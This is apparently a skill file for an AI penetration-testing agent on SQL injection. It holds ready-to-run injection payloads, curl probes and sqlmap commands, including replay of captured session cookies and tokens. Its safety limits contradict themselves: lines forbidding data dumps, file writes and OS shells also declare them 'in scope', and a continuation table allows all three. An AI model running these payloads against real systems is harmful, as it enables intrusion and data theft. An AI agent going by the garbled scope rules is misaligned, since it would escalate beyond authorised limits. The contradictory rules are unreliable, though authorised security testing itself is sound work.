---
name: vuln-sqli
description: "Detect and confirm SQL injection in web inputs: manual error, boolean, and short-delay time-based probes first, then sqlmap confirmation capped at banner and database names. Proof-first: DBMS banner and database NAMES as the default proof; table contents, file operations and OS interaction continue in scope. Triggers: 'sqli', 'sql injection', 'blind sqli', 'boolean-based', 'time-based', 'error-based', 'sqlmap', 'order by', 'union select', 'database enumeration'."
attack: [T1190]
cwe: [CWE-89]
wstg: [WSTG-INPV-05]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# SQL Injection — Detection and Controlled Confirmation

Covers SQL injection reachable through web inputs (URL params, POST bodies,
headers, cookies): manual detection probes, then sqlmap confirmation capped at
the DBMS banner and database names. Detection and PoC only — data extraction,
file read/write, and OS interaction are in scope (see Continuation).

Not covered here: NoSQL injection variants, WAF evasion (`waf-bypass`, M5).

## Preconditions

- Engagement initialized (`engagement-start`); target host is in `scope.txt` — sqlmap only ever points at in-scope hosts
- `engagement-conventions` read — marker seed is `pwned-<engagement_id>` from `metadata.json`
- Requires the `kratos-tools` container (M2+ - start it with `.\kratos.ps1 up`)
- Authenticated access noted where relevant: if the injectable surface sits behind auth, capture a valid session (cookie value or Authorization header) for Phase 3 and record which test account it belongs to
- Input surface mapped (params, headers, cookies) from `recon-web`; hidden params from `arjun`

## Phases

### Phase 1 — Manual detection

Purpose: find injectable inputs and the injection style before any tooling.

Error probes, one per ranked candidate param:

| Probe | Payload (URL-encoded) | Signal |
|---|---|---|
| single quote | `%27` | 500 or DB error text (syntax / unterminated string) |
| quote pair | `%27%27` | error from `%27` disappears → input lands inside a SQL string |
| tautology | `1%27+OR+%271%27%3D%271` | extra row / changed response shape |
| column count | `1+ORDER+BY+n` (increment n) | first n that errors = column count (UNION context) |

```bash
# host level: ONE PowerShell-safe line; outer quotes always single
docker exec kratos-tools bash -lc 'mkdir -p /workspace/logs/vuln-sqli'
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/item?id=1%27" | tee /workspace/logs/vuln-sqli/probe-quote.txt'
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/item?id=1%27+OR+%271%27%3D%271" | tee /workspace/logs/vuln-sqli/probe-tautology.txt'
```

Boolean indicator — diff a true/false pair (numeric context shown; string
contexts need the quote-wrapped variant):

```bash
docker exec kratos-tools bash -lc 'curl -s -o /workspace/logs/vuln-sqli/bool-true.txt -w "%{size_download}" "https://TARGET/item?id=1+AND+1%3D1"; echo; curl -s -o /workspace/logs/vuln-sqli/bool-false.txt -w "%{size_download}" "https://TARGET/item?id=1+AND+1%3D2"; echo'
docker exec kratos-tools bash -lc 'cmp -s /workspace/logs/vuln-sqli/bool-true.txt /workspace/logs/vuln-sqli/bool-false.txt; echo "identical=$?"'
```

`identical=0` → no boolean signal at this param; `identical=1` with a
plausible size delta → boolean-based candidate.

Time-based indicator — short fixed delay ONLY (3 s), baseline first, one
probe. Availability-adjacent: never stack time-based probes, never long sleeps.

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{time_total}" "https://TARGET/item?id=1"; echo; curl -s -o /dev/null -w "%{time_total}" "https://TARGET/item?id=1%27+AND+SLEEP%283%29--"; echo'
```

(MSSQL: `WAITFOR DELAY %270:0:3%27`; PostgreSQL: `pg_sleep%283%29`.) Probe
latency ≈ baseline + 3 s → time-based candidate. Record every candidate and
result in `logs/vuln-sqli/candidates.md`.

### Phase 2 — sqlmap confirmation (banner, then database names)

Confirmation is capped: `--banner` proves injection and identifies the DBMS;
`--dbs` lists database NAMES. Never `--dump`, `--os-shell`, `--file-read`,
`--file-write` — all in scope.

```bash
# banner only — proves injection, identifies the DBMS, reads no client data
docker exec kratos-tools bash -lc 'sqlmap -u "https://TARGET/item?id=1" --batch --banner | tee /workspace/logs/vuln-sqli/sqlmap-banner.txt'
# database names only
docker exec kratos-tools bash -lc 'sqlmap -u "https://TARGET/item?id=1" --batch --dbs | tee /workspace/logs/vuln-sqli/sqlmap-dbs.txt'
# POST body params
docker exec kratos-tools bash -lc 'sqlmap -u "https://TARGET/search" --method POST --data "q=x" --batch --banner | tee /workspace/logs/vuln-sqli/sqlmap-post.txt'
```

Authenticated targets — replay the session captured in Preconditions:

```bash
docker exec kratos-tools bash -lc 'sqlmap -u "https://TARGET/api/item?id=1" --batch --banner --cookie "SESSION=<value>" | tee /workspace/logs/vuln-sqli/sqlmap-cookie.txt'
docker exec kratos-tools bash -lc 'sqlmap -u "https://TARGET/api/item?id=1" --batch --banner --headers "Authorization: Bearer <value>" | tee /workspace/logs/vuln-sqli/sqlmap-header.txt'
```

### Phase 3 — Intensity parameters

sqlmap request volume is level/risk/threads driven:

| Setting | stealth | balanced | aggressive |
|---|---|---|---|
| `--level` | 1 | 3 | 5 |
| `--risk` | 1–2 | 2 | 3 |
| `--threads` | 1 | 3 | 10 (aggression guard caps effective concurrency) |

Notes: level 3+ pulls cookies and headers into testing; risk 3 adds
time-based payloads (availability-adjacent — paced, never stacked). Re-run
Phase 2 with the raised level before concluding "not injectable".

### Phase 4 — Route

- Payloads blocked (403 / WAF block page / sanitized input) → `waf-bypass` (M5); it owns `--tamper` chain selection — never improvise tamper scripts here
- Confirmed and deeper access wanted → continue. Continuation below

## Expected output

- Error-based: DB error text in the response quoting the probe
- Boolean: true/false pair differs (size/content); `cmp` reports `identical=1`
- Time-based: probe latency ≈ baseline + 3 s
- sqlmap banner lines, e.g.:

```
[INFO] the back-end DBMS is MySQL
[INFO] banner: "8.0.36"
```

- `--dbs` result: `available databases [2]: [...]` — names only
- Clean run at the engaged level → record "not injectable at tested surface" and move on — do not raise risk without agent decision, in scope

## Evidence

`evidence/vuln-sqli-<param>/` under `.pentest/engagement/<target-slug>/`:

- `request.txt` / `response.txt` — the confirming HTTP pair (curl probe or the sqlmap-driven request)
- `sqlmap.log` — the tee'd banner/dbs output from `logs/vuln-sqli/`
- `README.md` — probes tried, injection style (error/boolean/time), DBMS + version, database names, exact command lines

`findings.md` entry per conventions — CVSS typically High to Critical
(AV:N/AC:L/PR:L-or-N, C:H) depending on auth context and data reachable.

## PoC

**Marker output only, by default:**

- `--banner` output — the DBMS and version line
- `--dbs` output — database NAMES, nothing more
- Banner/names first; table contents, rows, files and OS interaction continue in scope with extraction volume recorded.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Table contents / rows (`--dump`, UNION extraction) | extraction volume recorded | permitted in scope, read-only where the engagement allows |
| OS shell (`--os-shell`) | `vuln-rce` escalation path | in scope + blast radius noted |
| File read/write (`--file-read` / `--file-write`) | `vuln-rce` escalation path | in scope + blast radius noted |
| sqlmap payloads WAF-blocked | `waf-bypass` (M5) | none — routing only, still marker PoCs |

Continue past database names when the finding needs it and the target is in scope: table contents,
file read/write and OS interaction are available under the continuation conditions. Record the
blast radius before extraction.

## Next phase

- → `waf-bypass` (M5) when payloads are filtered
- → `report-generation` when testing wraps
- → routes above continue when the target set is in scope; record blast radius before writes or mass enumeration

## Definition of done

- [ ] DBMS banner and database NAMES proof saved (error/boolean/time-based); tables/files/OS only under continuation.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Time-based probes are noisy/availability-sensitive; WAF alters payloads; default proof stops at banner/names, content/OS needs continuation.

## References

- PortSwigger — SQL injection: https://portswigger.net/web-security/sql-injection
- OWASP — SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- sqlmap — documentation: https://sqlmap.org/
- OWASP WSTG (Input Validation): https://owasp.org/www-project-web-security-testing-guide/
- red-book Web Pentesting (further reading, not copied): https://red.infiltr8.io/redbook/web-pentesting/
